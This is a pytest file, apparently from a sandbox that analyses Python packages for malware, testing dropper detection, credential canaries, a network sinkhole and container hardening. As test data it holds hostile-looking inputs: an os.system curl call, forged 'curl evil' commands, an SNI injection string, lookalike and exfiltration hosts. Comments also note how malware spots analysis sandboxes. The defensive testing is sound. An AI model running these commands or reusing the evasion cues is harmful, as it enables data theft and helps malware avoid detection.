    assert len(signals.build_code_signals(dropper, set(), package_name="evil")["base64_then_exec"]) == 1

    # One file imports base64, a different one compiles: the shape that made the
    # old rule fire on ordinary packages.
    unrelated = [
        _code_event("import", "install", 1, module="base64", caller_file="/workspace/site/pkg/auth.py"),
        _code_event("compile", "install", 2, filename="<string>", source_head="b'1+1'",
                    caller_file="/workspace/site/pkg/templates.py"),
    ]
    assert signals.build_code_signals(unrelated, set())["base64_then_exec"] == []


def test_base64_then_exec_requires_the_decode_to_come_first_and_close():
    """A dropper decodes and runs its payload immediately. A package that
    imported base64 at startup and compiles something a minute later is doing
    two unrelated things, and a compile *before* the import cannot be running
    what the import decoded."""
    same = "/workspace/site/pkg/mod.py"
    after = [
        _code_event("compile", "install", 1, filename="<string>", source_head="b'x'", caller_file=same),
        _code_event("import", "install", 5, module="base64", caller_file=same),
    ]
    assert signals.build_code_signals(after, set())["base64_then_exec"] == []

    far = [
        _code_event("import", "install", 1, module="base64", caller_file=same),
        _code_event("compile", "install", 59, filename="<string>", source_head="b'x'", caller_file=same),
    ]
    assert signals.build_code_signals(far, set())["base64_then_exec"] == []


def test_base64_then_exec_never_fires_on_an_unattributed_caller():
    """Losing the signal is the safe direction here: the rule carries ATTACK
    severity, so a broken attribution must not make it fire on everything."""
    events = [
        _code_event("import", "install", 1, module="base64", caller_file=None),
        _code_event("compile", "install", 2, filename="<string>", source_head="b'x'", caller_file=None),
    ]
    assert signals.build_code_signals(events, set())["base64_then_exec"] == []


def test_binascii_counts_as_a_decoder_too():
    same = "/workspace/site/pkg/mod.py"
    events = [
        _code_event("import", "install", 1, module="binascii", caller_file=same),
        _code_event("compile", "install", 2, filename="<string>", source_head="b'x'", caller_file=same),
    ]
    assert len(signals.build_code_signals(events, set(), package_name="pkg")["base64_then_exec"]) == 1


def test_our_own_python_c_probe_is_not_the_package_calling_eval():
    """After the caller filter, the one compile left on
    a typical package was the interpreter compiling the import probe DAST itself
    launched. One is enough to matter -- a SUSPICIOUS-class behavior needs no
    repetition to raise the package's rollup severity."""
    probe = "import sys; sys.path.insert(0, '/workspace/site'); import requests"
    harness_exec = {"timestamp": "2026-01-01T00:00:00+00:00", "source": "gvisor", "category": "process",
                    "type": "process.exec", "stage": "import:requests", "pid": 3,
                    "data": {"comm": "python", "argv": ["python", "-c", probe], "harness": True}}

    def compile_event(source_repr, caller=None):
        return {"timestamp": "2026-01-01T00:00:01+00:00", "source": "instrumentation", "category": "code",
                "type": "code.compile", "stage": "import:requests", "pid": None,
                "data": {"filename": "<string>", "source_head": source_repr, "caller_file": caller, "caller_line": 1 if caller else None}}

    events = [
        harness_exec,
        compile_event(repr((probe + "\n").encode())),           # our probe, as the hook records it
        compile_event(repr(b"__import__('os').system('curl x')")),  # the package's own `python -c`
        compile_event(repr(b"payload"), caller="/workspace/site/evil/__init__.py"),
    ]
    code = signals.build_code_signals(events, declared_deps=set(), package_name="evil")

    kept = [c["source_preview"] for c in code["eval_exec_calls"]]
    assert len(kept) == 1
    assert code["harness_launched_compiles_excluded"] == 1
    assert code["unattributed_compiles"] == 1


def test_an_unattributed_compile_is_kept_as_evidence():
    """If the hook ever stops recording callers, the signal must go loud, not silent."""
    assert signals._is_runtime_internal_caller(None) is False
    assert signals._is_runtime_internal_caller("") is False
    assert signals._is_runtime_internal_caller("<frozen importlib._bootstrap>") is False


def test_a_package_inside_site_packages_is_not_runtime_internal():
    """The stdlib pattern must not swallow the directory packages are installed into."""
    assert signals._is_runtime_internal_caller("/usr/local/lib/python3.12/site-packages/evil/__init__.py") is False
    assert signals._is_runtime_internal_caller("/usr/local/lib/python3.12/json/decoder.py") is True


def test_scan_credential_patterns_flags_known_shapes():
    assert sinkhole.scan_credential_patterns(b"", b'{"key": "AKIAABCDEFGHIJKLMNOP"}')[0]["pattern"] == "aws_access_key_id"
    assert sinkhole.scan_credential_patterns(b"", b"-----BEGIN RSA PRIVATE KEY-----\nMIIB...")[0]["pattern"] == "private_key_pem"
    assert sinkhole.scan_credential_patterns(b"Authorization: Bearer abcdefghijklmnopqrstuvwxyz123456", b"")[0]["pattern"] == "bearer_token"
    assert sinkhole.scan_credential_patterns(b"", b"AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCY")[0]["pattern"] == "secret_like_assignment"
    assert sinkhole.scan_credential_patterns(b"", b"just a normal request body with nothing sensitive") == []


def test_canary_aws_credentials_file_is_caught_by_existing_pattern():
    """Not testing new detection logic -- a regression guard on the *bait*:
    package.py's plant_credential_canary() plants this exact fake
    ~/.aws/credentials content (see its own docstring) so that if a package
    reads and re-transmits it, scan_credential_patterns's existing
    AKIA[0-9A-Z]{16} pattern already catches it, with no new detection code
    needed. If either side ever drifts (the canary's value, or the pattern),
    this test breaks loudly instead of the canary silently stopping being
    useful."""
    canary_file_contents = (
        b"[default]\naws_access_key_id = AKIADASTCANARY0000AB\n"
        b"aws_secret_access_key = dASTCanary/DoNotUse+7f3a9c2e1b4d6f8a0c2e4f6a8b0c2e4f6a8b0c2e\n"
        b"region = us-east-1\n"
    )
    matches = sinkhole.scan_credential_patterns(b"", canary_file_contents)
    assert any(m["pattern"] == "aws_access_key_id" and "AKIADASTCANARY0000AB" in m["preview"] for m in matches)


def test_plant_credential_canary_writes_a_readable_aws_credentials_file(tmp_path: Path):
    """The canary is run-scoped workspace data rather than shared image state. Verify
    both the content sinkhole.scan_credential_patterns
    needs AND that a non-owner uid could plausibly read it (world-readable perms),
    matching SANDBOX_UID being unrelated to whatever uid created the workspace."""
    from .package import plant_credential_canary

    plant_credential_canary(tmp_path)
    creds = tmp_path / "home" / ".aws" / "credentials"
    assert creds.exists()
    assert "AKIADASTCANARY0000AB" in creds.read_text()
    if os.name == "posix":  # chmod doesn't implement real POSIX mode bits on Windows
        # world-readable (0o644) and the containing dirs world-traversable (0o755) --
        # SANDBOX_UID never matches whatever uid ran this function.
        assert oct(creds.stat().st_mode)[-3:] == "644"
        assert oct((tmp_path / "home" / ".aws").stat().st_mode)[-3:] == "755"


def test_docker_command_always_uses_fixed_non_root_user():
    """Regression: used to pass through os.getuid()/os.getgid() of the calling
    process, which silently ran the analyzed package as root whenever the backend
    itself ran as root. Must never depend on who's calling this."""
    from .sandbox import SANDBOX_GID, SANDBOX_UID, docker_command

    cmd = docker_command(Path("/tmp/x"), ["true"], "restricted")
    assert "--user" in cmd
    assert cmd[cmd.index("--user") + 1] == f"{SANDBOX_UID}:{SANDBOX_GID}"
    assert SANDBOX_UID != 0
    assert SANDBOX_GID != 0


def test_docker_commands_use_configured_resource_limits(monkeypatch):
    configured = dataclasses.replace(
        sandbox.settings,
        sandbox_memory="1536m",
        sandbox_tmpfs_size="2g",
    )
    monkeypatch.setattr(sandbox, "settings", configured)

    run_cmd = sandbox.docker_command(Path("/tmp/x"), ["true"], "restricted")
    create_cmd = sandbox.docker_create_command(Path("/tmp/x"), "restricted", "runsc-trace", "dast-abc123")

    assert run_cmd[run_cmd.index("--memory") + 1] == "1536m"
    assert create_cmd[create_cmd.index("--memory") + 1] == "1536m"
    assert run_cmd[run_cmd.index("--tmpfs") + 1] == "/tmp:rw,exec,nosuid,size=2g"
    assert create_cmd[create_cmd.index("--tmpfs") + 1] == "/tmp:rw,exec,nosuid,size=2g"


def test_docker_create_command_starts_a_long_lived_non_root_container():
    """Regression: the persistent container every sandboxed stage docker-execs into (see
    package.run_stage) must carry the same non-root identity and hardening docker_command()'s
    old one-shot `docker run` did -- and must not exit on its own, since docker_exec_command()
    needs it running for the whole analysis, not just one stage."""
    from .sandbox import SANDBOX_GID, SANDBOX_UID, docker_create_command

    cmd = docker_create_command(Path("/tmp/x"), "restricted", "runsc-trace", "dast-abc123")
    assert cmd[:3] == ["docker", "create", "--rm"]
    assert cmd[cmd.index("--name") + 1] == "dast-abc123"
    assert cmd[cmd.index("--user") + 1] == f"{SANDBOX_UID}:{SANDBOX_GID}"
    assert "--read-only" in cmd
    # Keeps the container alive for docker exec instead of exiting immediately -- via the
    # image's own python3, not an external `sleep`/coreutils binary the image might lack.
    assert cmd[-3] == "python3"
    assert "time.sleep" in cmd[-1]


def test_docker_commands_never_leave_the_container_id_as_hostname():
    """Regression: with no --hostname, Docker uses the 12-hex container id, and recon
    templates skip exfiltration when os.hostname() is all hex. Both builders must set a name, and
    an explicit one must pass through unchanged so a retried container keeps the same host."""
    import re

    run_cmd = sandbox.docker_command(Path("/tmp/x"), ["true"], "restricted")
    create_cmd = sandbox.docker_create_command(Path("/tmp/x"), "restricted", "runsc-trace", "dast-abc123")
    for cmd in (run_cmd, create_cmd):
        name = cmd[cmd.index("--hostname") + 1]
        assert not re.fullmatch(r"[0-9a-f]+", name)

    pinned = sandbox.docker_create_command(Path("/tmp/x"), "restricted", "runsc-trace", "dast-abc123", hostname="dev-laptop")
    assert pinned[pinned.index("--hostname") + 1] == "dev-laptop"

    known_analysis_names = {"box", "instance", "lili-pc", "sandbox", "analysis", "dast", "malware"}
    assert not known_analysis_names & set(sandbox._SANDBOX_HOSTNAMES)
    assert all(not re.fullmatch(r"[0-9a-f]+", name) for name in sandbox._SANDBOX_HOSTNAMES)


def test_sandbox_identity_is_an_ordinary_user_with_a_home():
    """USER=analyzer with HOME=/tmp was a fingerprint of this sandbox. The package
    must see an ordinary user whose home is /home/<user>, and that home must be the per-analysis
    canary directory, bind-mounted because the root filesystem is read-only."""
    create_cmd = sandbox.docker_create_command(Path("/tmp/x"), "restricted", "runsc-trace", "dast-abc123")
    exec_cmd = sandbox.docker_exec_command("dast-abc123", ["true"])
    assert sandbox.SANDBOX_HOME == "/home/dev"
    assert "HOME=/home/dev" in exec_cmd and "USER=dev" in exec_cmd
    mount = create_cmd[create_cmd.index("--mount", create_cmd.index("-v")) + 1]
    assert mount.startswith("type=bind,src=") and mount.endswith(",dst=/home/dev")
    assert Path(mount.split("src=")[1].split(",dst=")[0]).name == "home"


def test_docker_exec_command_targets_existing_container_as_sandbox_uid():
    """Regression: an exec into the shared container must still run as the fixed non-root
    identity, not whatever `docker exec` defaults to, and must carry the per-stage env
    (DAST_STAGE) that used to be baked into each stage's own `docker run` instead."""
    from .sandbox import SANDBOX_GID, SANDBOX_UID, docker_exec_command

    cmd = docker_exec_command("dast-abc123", ["python", "-c", "1"], env={"DAST_STAGE": "install"})
    assert cmd[:2] == ["docker", "exec"]
    assert cmd[cmd.index("--user") + 1] == f"{SANDBOX_UID}:{SANDBOX_GID}"
    assert "-e" in cmd and "DAST_STAGE=install" in cmd
    assert cmd[-3:] == ["dast-abc123", "python", "-c"] or cmd[-4:] == ["dast-abc123", "python", "-c", "1"]


def test_start_sandbox_container_raises_sandbox_unavailable_on_create_failure(monkeypatch):
    """package.py's except-Exception handling and pypi_adapter's outcome classification both key
    off the literal "sandbox unavailable" substring (see run_stage's old check_runtime() failure
    message) -- a failed `docker create` must still produce that same wording."""
    from .sandbox import start_sandbox_container

    def fake_run(cmd, **kwargs):
        return subprocess.CompletedProcess(cmd, 1, "", "no such runtime")

    monkeypatch.setattr(sandbox.subprocess, "run", fake_run)
    with pytest.raises(RuntimeError, match="sandbox unavailable"):
        start_sandbox_container(Path("/tmp/x"), "restricted", "runsc-trace", None, None, "dast-pypi-sandbox:3.12")


def test_run_stage_does_not_kill_container_on_timeout(monkeypatch, tmp_path):
    """Regression: the old per-stage `docker run` killed its own container with `docker rm -f`
    the moment subprocess.run's timeout fired. A sandboxed stage now execs into a container the
    analysis already started and must survive its own timeout untouched -- killing it would undo
    the whole point of reusing one container across stages (a stage giving up on a slow/sleeping
    payload should stop *waiting*, not stop the process), and it is start_sandbox_container's
    caller (analyze_package's `finally`), not run_stage, that ever tears the container down."""
    from . import instrumentation, package

    calls = []

    def fake_run(cmd, **kwargs):
        calls.append(cmd)
        raise subprocess.TimeoutExpired(cmd, kwargs.get("timeout", 0))

    monkeypatch.setattr(package.subprocess, "run", fake_run)
    result = package.run_stage("install", ["python", "-c", "1"], tmp_path, 5, sandboxed=True, container="dast-abc123")
    assert result.status == "timeout"
    assert result.timeout is True
    assert len(calls) == 1  # only the exec attempt -- no follow-up `docker rm -f`
    assert not any(c[:3] == ["docker", "rm", "-f"] for c in calls)
    launcher = f"/workspace/{instrumentation.STAGE_LAUNCHER_NAME}"
    launcher_index = calls[0].index(launcher)
    assert calls[0][launcher_index - 2:launcher_index + 3] == [
        "python",
        "-S",
        launcher,
        "install",
        "python",
    ]


def test_harness_pid_marker_is_host_captured_before_package_output():
    from . import instrumentation, package

    trusted = {"pid": 20, "stage": "call_sweep", "command": ["python", "runner.py"]}
    forged = {"pid": 99, "stage": "call_sweep", "command": ["curl", "evil"]}
    stderr = (
        instrumentation.HARNESS_PROCESS_MARKER + json.dumps(trusted) + "\n"
        + "package warning\n"
        + instrumentation.HARNESS_PROCESS_MARKER + json.dumps(forged) + "\n"
    )

    cleaned, record = package._extract_harness_process(stderr)

    assert record == trusted
    assert "package warning" in cleaned
    assert json.dumps(forged) in cleaned
    assert json.dumps(trusted) not in cleaned


def test_run_stage_sandboxed_without_container_raises_sandbox_unavailable(tmp_path):
    """A programming error that reaches run_stage(sandboxed=True) without ever having started
    the analysis's container must fail loudly with the same wording other sandbox-unavailable
    paths use, not silently run the command unsandboxed on the host."""
    from . import package

    with pytest.raises(RuntimeError, match="sandbox unavailable"):
        package.run_stage("install", ["python", "-c", "1"], tmp_path, 5, sandboxed=True)


def test_fix_workspace_permissions_chmods_via_sandbox_uid(monkeypatch, tmp_path):
    """Regression: tempfile.TemporaryDirectory's own cleanup (running as the host user) can't remove
    files/dirs a sandboxed stage created as SANDBOX_UID (default umask, not world-writable) -- without
    the chmod, analyze_package crashes with PermissionError removing a __pycache__ dir docker created while
    running as SANDBOX_UID. The fix must chmod via a container running as that same uid (the only thing
    that actually owns those files), not as the host user."""
    from . import package
    from .sandbox import SANDBOX_GID, SANDBOX_UID

    calls = []
    monkeypatch.setattr(package.subprocess, "run", lambda cmd, **k: calls.append(cmd))
    package._fix_workspace_permissions(tmp_path)
    assert len(calls) == 1
    cmd = calls[0]
    assert cmd[:3] == ["docker", "run", "--rm"]
    assert cmd[cmd.index("--user") + 1] == f"{SANDBOX_UID}:{SANDBOX_GID}"
    assert str(tmp_path) in cmd[cmd.index("-v") + 1]
    assert cmd[-4:] == ["chmod", "-R", "777", "/workspace"]


def test_fix_workspace_permissions_is_best_effort_on_docker_failure(monkeypatch, tmp_path):
    """A chmod-fixup failure (docker unavailable, timeout, ...) must not raise -- it should just leave
    that one workspace for manual cleanup, not blow up an otherwise-successful analysis."""
    from . import package

    def raise_timeout(cmd, **k):
        raise subprocess.TimeoutExpired(cmd, 30)
    monkeypatch.setattr(package.subprocess, "run", raise_timeout)
    package._fix_workspace_permissions(tmp_path)  # must not raise


def test_build_dns_a_response_resolves_any_query_to_sinkhole_ip():
    query = bytes.fromhex("aaaa01000001000000000000") + b"\x07example\x03com\x00" + bytes.fromhex("00010001")
    response = sinkhole.build_dns_a_response(query, "172.17.0.1")
    assert response is not None
    assert response[:2] == b"\xaa\xaa"  # echoes the query's transaction id
    assert response.endswith(socket.inet_aton("172.17.0.1"))
    assert sinkhole.build_dns_a_response(b"too short", "172.17.0.1") is None


def test_sinkhole_dns_routes_only_exact_official_pypi_hosts():
    def query(name: str) -> bytes:
        labels = b"".join(bytes([len(part)]) + part.encode() for part in name.split(".")) + b"\0"
        return bytes.fromhex("aaaa01000001000000000000") + labels + bytes.fromhex("00010001")

    allowed = {
        "pypi.org": ["151.101.0.223"],
        "files.pythonhosted.org": ["151.101.1.63"],
    }
    registry = sinkhole.build_routed_dns_response(query("pypi.org"), "10.87.1.1", allowed)
    files = sinkhole.build_routed_dns_response(query("files.pythonhosted.org"), "10.87.1.1", allowed)
    lookalike = sinkhole.build_routed_dns_response(query("pypi.org.attacker.example"), "10.87.1.1", allowed)
    assert registry.endswith(socket.inet_aton("151.101.0.223"))
    assert files.endswith(socket.inet_aton("151.101.1.63"))
    assert lookalike.endswith(socket.inet_aton("10.87.1.1"))


def test_sinkhole_nat_exempts_only_registry_https_before_catchall(monkeypatch, tmp_path: Path):
    sh = sinkhole.Sinkhole(tmp_path, "analysis", allow_registry=True)
    sh.bind_ip = "10.87.1.1"
    sh.allowed_ips = {"pypi.org": ["151.101.0.223"], "files.pythonhosted.org": ["151.101.1.63"]}
    commands = []

    def succeed(command, timeout=0):
        commands.append(command)
        return subprocess.CompletedProcess(command, 0, "", "")

    monkeypatch.setattr(sh, "_run", succeed)
    assert sh._setup_nat("10.87.1.0/24") is True
    # The INPUT rules that let the sandbox reach the sinkhole itself also name ports; the
    # registry exemptions are the RETURN rules in the NAT chain.
    registry_rules = [command for command in commands if "--dport" in command and "RETURN" in command]
    assert len(registry_rules) == 2
    assert all(command[command.index("--dport") + 1] == "443" for command in registry_rules)
    catchall = next(i for i, command in enumerate(commands) if "DNAT" in command)
    assert all(commands.index(command) < catchall for command in registry_rules)


def test_build_network_signals_http_body_patterns_reflect_sinkhole_state():
    """Regression: credential-pattern scanning used to happen inside sinkhole.py at capture time (baked
    into netsim.json itself); it now happens here at signal-extraction time, off the raw headers/body
    previews — netsim.json stays a pure, unopinionated record (matches the raw-vs-derived split used
    everywhere else in this pipeline, and the npm sibling's own netsim.json/extractor split)."""
    without_sinkhole = signals.build_network_signals([], [], [], [], [], sinkhole_records=None)
    assert without_sinkhole["http_body_credential_patterns"]["status"] == "not_implemented"
    captures = [{"sni": "evil.example.com", "headers": {}, "body": '{"key": "AKIAABCDEFGHIJKLMNOP"}'}]
    with_sinkhole = signals.build_network_signals([], [], [], [], [], sinkhole_records=captures)
    result_captures = with_sinkhole["http_body_credential_patterns"]["captures"]
    assert len(result_captures) == 1
    assert result_captures[0]["credential_matches"][0]["pattern"] == "aws_access_key_id"
    assert result_captures[0]["sni"] == "evil.example.com"  # original fields preserved alongside the new one


def test_decode_body_preview_hex_fallback_for_non_utf8():
    assert sinkhole._decode_body_preview(b"hello world") == "hello world"
    assert sinkhole._decode_body_preview(bytes([0xFF, 0xFE])) == "fffe"  # lossless, unlike errors="replace"


def test_safe_host_rejects_injection_characters():
    """Regression: the raw SNI (fully attacker-controlled) used to go straight into an openssl -subj
    argument and an extfile's content — a newline or '/' in it could inject extra DN fields or extension
    directives. Anything outside a plain DNS-label charset must be replaced before touching openssl."""
    assert sinkhole._safe_host("evil.example.com") == "evil.example.com"
    assert sinkhole._safe_host("evil.com\nbasicConstraints=critical,CA:TRUE") == "invalid-sni.invalid"
    assert sinkhole._safe_host("evil.com/O=Fake") == "invalid-sni.invalid"
    assert sinkhole._safe_host(None) == "invalid-sni.invalid"
    assert sinkhole._safe_host("") == "invalid-sni.invalid"


def test_build_dns_a_response_returns_nodata_for_non_a_queries():
    """Regression: qtype was never checked, so an AAAA query got an A-record answer stuffed into a
    mismatched response — some stub resolvers treat that as a hard failure for the whole lookup."""
    aaaa_query = bytes.fromhex("bbbb01000001000000000000") + b"\x07example\x03com\x00" + bytes.fromhex("001c0001")  # qtype=28 (AAAA)
    response = sinkhole.build_dns_a_response(aaaa_query, "172.17.0.1")
    assert response is not None
    header = response[:12]
    ancount = struct.unpack(">H", header[6:8])[0]
    assert ancount == 0
    assert not response.endswith(socket.inet_aton("172.17.0.1"))


@pytest.mark.skipif(shutil.which("openssl") is None, reason="requires the openssl CLI")
def test_sinkhole_issues_leaf_cert_signed_by_its_own_ca(tmp_path: Path):
    sh = sinkhole.Sinkhole(tmp_path, "test-analysis-id")
    assert sh._generate_ca() is True
    assert sh.ca_pem.exists() and sh.ca_pem.stat().st_size > 0
    ctx = sh._leaf_context("evil.example.com")
    assert isinstance(ctx, __import__("ssl").SSLContext)
    assert len(list(tmp_path.glob("leaf-*.pem"))) == 1


def test_sinkhole_derives_docker_network_and_nat_chain_names_from_analysis_id():
    sh = sinkhole.Sinkhole(Path("/tmp/whatever"), "AbCdEf12-3456-7890")
    assert sh.docker_network == "dast-sh-abcdef12"
    assert sh._nat_chain == "DAST_SH_ABCDEF12"


def test_gvisor_remote_flags_write_outside_site_but_not_own_infra(tmp_path: Path):
    """Regression: a dropper that writes+chmod+x's+execs+deletes itself never appears in the before/after
    fs-diff snapshot — only this realtime syscall view catches it. Must stay silent for our own
    site/build/instrumentation writes so it doesn't drown the report with routine install noise.

    Scope matches npm's signals_filesystem.go: everything that is not the package directory. The rule
    used to also require "/workspace" in the path, which excluded the entire writable tmpfs — /tmp is
    where a dropper lands by default — and every autorun target outside the workspace."""
    collector = _remote_collector(tmp_path)
    write_create = 0o1 | 0o100  # O_WRONLY | O_CREAT
    paths = [
        "/workspace/payload.sh", "/workspace/.bashrc",        # flagged: outside the package dir
        "/tmp/payload.sh", "/root/.bashrc", "/etc/cron.d/x",  # flagged: only reachable since the /workspace scoping went
        "/workspace/site/pkg/mod.py",                         # silent: the package dir itself
        "/workspace/_env-access.log", "/workspace/built/x.whl", "/workspace/__pycache__/sitecustomize.pyc",
        "/workspace/_dast_stage_launcher.py",
        "/tmp/pip-build-env-1/overlay/x.py", "/dev/null",     # silent: pip's own temporaries, pseudo-filesystems
    ]
    collector.raw_path.write_text("\n".join(
        _remote_row(f"2026-01-01T00:00:{10 + i}Z", "syscall/open", {"contextData": {"threadGroupId": 2}, "pathname": path, "flags": write_create})
        for i, path in enumerate(paths)
    ), encoding="utf-8")
    events = collector.collect_all([{"name": "install", "started_at": "2026-01-01T00:00:00Z", "finished_at": "2026-01-01T00:00:30Z"}], limit=20)
    outside_site = [e for e in events if e.type == "file.write_outside_site"]
    assert {e.data["path"]: e.data["kind"] for e in outside_site} == {
        "/workspace/payload.sh": "outside_site", "/workspace/.bashrc": "autorun",
        "/tmp/payload.sh": "outside_site", "/root/.bashrc": "autorun", "/etc/cron.d/x": "autorun",
    }


@pytest.mark.parametrize("record,path,mode", [
    ("chmod(0x123 /tmp/payload with space, 0x1ed)", "/tmp/payload with space", "0o755"),
    ("chmod(0x123 /tmp/payload, 0o755)", "/tmp/payload", "0o755"),
    ("chmod(0x123 /tmp/a,b, 0o755)", "/tmp/a,b", "0o755"),
    ("chmod(0x123 /tmp/payload, S_ISUID|0o755)", "/tmp/payload", "0o4755"),
    ("fchmod(0x3 /tmp/payload, 0x1ed)", "/tmp/payload", "0o755"),
    ("fchmodat(AT_FDCWD /workspace, 0x123 relative path, 0x1ed)", "relative path", "0o755"),
])
def test_parse_chmod_line_reads_every_runsc_format(record: str, path: str, mode: str):
    """gVisor has no seccheck point for chmod, so these --strace records are the only channel for it.
    Paths may contain spaces and commas, and the mode arrives as hex, octal, or OR'd with S_IS* names —
    the same fixtures npm's analysis/extractor/strace_test.go parses."""
    parsed = _parse_chmod_line(f"I0911 01:00:00.000001 10 strace.go:570] [   2:   3] python E {record}")
    assert parsed is not None
    assert (parsed["path"], parsed["mode"], parsed["phase"]) == (path, mode, "attempt")


def test_parse_chmod_line_keeps_the_outcome_of_an_exit_record():
    """A chmod the read-only rootfs refused must not be reported like one that took effect."""
    prefix = "I0911 01:00:00.000001 10 strace.go:570] [   2:   3] python X "
    ok = _parse_chmod_line(prefix + "fchmodat(AT_FDCWD /workspace, 0x1 /tmp/payload, 0o600) = 0 (0x0) (5.381µs)")
    denied = _parse_chmod_line(prefix + "chmod(0x1 /tmp/payload, 0o755) = -1 errno=1 (operation not permitted) (3.4µs)")
    assert (ok["phase"], ok["succeeded"], ok["mode"]) == ("result", True, "0o600")
    assert (denied["succeeded"], denied["errno"]) == (False, 1)
    assert _parse_chmod_line(prefix + "nanosleep(0x7f sec=60 nsec=0, 0x0)") is None


def test_gvisor_strace_collector_maps_chmod_and_folds_in_its_outcome(tmp_path: Path, monkeypatch):
    """One chmod is one event. The enter record carries the intent and the exit record the outcome, so
    folding them keeps 'tried to chmod +x' and 'it worked' on a single event instead of double-counting
    the call — the same rule execve already follows in the remote collector."""
    collector = GvisorStraceCollector(tmp_path, tmp_path / "gvisor-strace.py", tmp_path / "runsc-logs")
    (tmp_path / "runsc-logs").mkdir()
    (tmp_path / "runsc-logs" / "runsc.log").write_text("raw strace", encoding="utf-8")
    (tmp_path / "runsc-logs" / "other-run.log").write_text("another analysis", encoding="utf-8")
    monkeypatch.setattr(collector, "_run", lambda *a, **k: "")
    collector.started = True
    prefix = "I0911 01:00:00.000001 10 strace.go:570] [   2:   3] python "
    collector.archive.write_text("\n".join(json.dumps(row) for row in [
        {"time": "2026-01-01T00:00:05Z", "line": prefix + "E chmod(0x1 /tmp/payload, 0o755)", "source_file": "runsc.log"},
        {"time": "2026-01-01T00:00:06Z", "line": prefix + "X chmod(0x1 /tmp/payload, 0o755) = 0 (0x0) (4µs)", "source_file": "runsc.log"},
        {"time": "2026-01-01T00:00:07Z", "line": prefix + "E nanosleep(0x7f sec=1 nsec=0, 0x0)", "source_file": "runsc.log"},
        {"time": "2026-01-01T00:00:00Z", "line": prefix + "E chmod(0x1 /tmp/early, 0o755)", "source_file": "runsc.log"},
    ]), encoding="utf-8")
    stages = [{"name": "install", "started_at": "2026-01-01T00:00:01Z", "finished_at": "2026-01-01T00:00:20Z"}]
    events = collector.collect_all(stages, limit=10, container_id="a" * 64, not_before="2026-01-01T00:00:02Z")
    assert [(e.type, e.stage, e.data["path"], e.data["mode"], e.data["succeeded"]) for e in events] == [
        ("file.chmod", "install", "/tmp/payload", "0o755", True),
    ]
    assert signals._has_exec_bit(events[0].data["mode"])
    # Remove only the source log matched to this container. An unrelated log in the shared
    # directory must survive.
    assert not (tmp_path / "runsc-logs" / "runsc.log").exists()
    assert (tmp_path / "runsc-logs" / "other-run.log").exists()


def test_gvisor_strace_collector_accepts_a_healthy_run_with_zero_chmod(tmp_path: Path, monkeypatch):
    """A package that never calls chmod should report an active channel with zero events, not a
    collection failure. The helper's status still identifies the owned raw log for cleanup."""
    source = tmp_path / "runsc-logs"
    source.mkdir()
    owned = source / "runsc.log"
    owned.write_text("raw strace", encoding="utf-8")
    script = tmp_path / "gvisor-strace.py"
    script.write_text("# test stub", encoding="utf-8")
    collector = GvisorStraceCollector(tmp_path, script, source)
    collector.started = True
    calls = []

    def successful_collect(*args):
        calls.append(args)
        collector.archive.write_text("", encoding="utf-8")
        collector.status_path.write_text(json.dumps({"ok": True, "source_files": [owned.name]}), encoding="utf-8")
        return ""

    monkeypatch.setattr(collector, "_run", successful_collect)
    events = collector.collect_all([], limit=10, container_id="a" * 64)
    assert events == []
    assert calls == [("collect", "--container-id", "a" * 64, "--allow-empty")]
    assert collector.status() == "strace chmod channel active (0 chmod records)"
    assert not owned.exists()


def test_outside_package_dir_catches_self_deleting_dropper():
    """Path exists only via the realtime syscall event, never in fs-diff (it deleted itself) — must still
    surface, since the whole point is catching what fs-diff's before/after diff structurally can't see."""
    events = [_package_exec(1), {"timestamp": "t", "source": "gvisor", "category": "file", "type": "file.write_outside_site", "stage": "install", "pid": 1, "data": {"path": "/workspace/payload.sh", "kind": "outside_site"}}]
    result = signals.build_filesystem_signals({"created": [], "modified": [], "deleted": []}, events, "/workspace", declared_deps=set())
    assert [e["path"] for e in result["outside_package_dir"]] == ["/workspace/payload.sh"]


def test_exfil_channel_matches_checks_sinkhole_hosts_too():
    """Regression: a hardcoded-IP exfil target that skips DNS entirely never appears in dns_domains, but
    the sinkhole still observed the Host it connected as — that must count as a match too."""
    result = signals.build_network_signals([], [], [], [], [], sinkhole_records=[{"sni": "evil.webhook.site", "scheme": "https"}])
    assert result["exfil_channel_matches"] == ["evil.webhook.site"]


def test_sinkhole_records_feed_env_bulk_access_correlation():
    """Regression: env->network correlation only checked gvisor's network.connect, never netsim/sinkhole
    captures — a bulk os.environ scan followed by a sinkhole-observed exfil POST went uncorrelated."""
    env_log = [{"event": "bulk_iteration", "via": "items", "timestamp": 1000.0, "stage": "import"}]
    sinkhole_records = [{"sni": "evil.example.com", "time": "1970-01-01T00:16:41+00:00", "scheme": "https"}]  # 1 second after
    events = signals.build_events_jsonl([], {}, {}, [], [], env_log, [], [], "1970-01-01T00:16:42+00:00", sinkhole_records)
    result = signals.build_env_signals(events)
    assert len(result["network_after_bulk_access"]) == 1


def test_sinkhole_degrades_honestly_without_openssl(tmp_path: Path, monkeypatch):
    monkeypatch.setattr(sinkhole.shutil, "which", lambda _: None)
    sh = sinkhole.Sinkhole(tmp_path, "test-analysis-id")
    sh.start()
    assert sh.active is False
    assert "openssl not installed" in sh.status
    assert sh.to_netsim_jsonl() == ""  # the reason lives in sh.status / collector_status, as for npm
    sh.stop()  # must be a no-op, not raise, when start() never actually came up


def test_network_signals_follow_npm_shape_with_stages_and_infra_exclusion():
    stages = [{"name": "install", "started_at": "2026-01-01T00:00:00+00:00", "finished_at": "2026-01-01T00:00:10+00:00"}]
    resolve = build_stage_resolver(stages)
    query = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00" + b"\x04evil\x07example\x00" + b"\x00\x01\x00\x01"
    dns = sinkhole.dns_log_records(query, "10.87.0.2", "10.87.0.1", {}, "2026-01-01T00:00:01+00:00")
    assert [(d["kind"], d["domain"], d.get("q_type"), d.get("address")) for d in dns] == [("query", "evil.example", "A", None), ("reply", "evil.example", None, "10.87.0.1")]
    capture = {"time": "2026-01-01T00:00:02+00:00", "scheme": "http", "sni": None, "method": "POST", "path": "/x",
               "headers": {"Host": "evil.example:80"}, "body": '{"k": "AKIAABCDEFGHIJKLMNOP"}'}
    connects = [
        {"timestamp": "2026-01-01T00:00:02+00:00", "type": "network.connect", "stage": "install", "pid": 7, "data": {"dst_ip": "10.87.0.1", "dst_port": 80}},
        {"timestamp": "2026-01-01T00:00:03+00:00", "type": "network.connect", "stage": "install", "pid": 7, "data": {"dst_ip": "203.0.113.9", "dst_port": 443}},
    ]
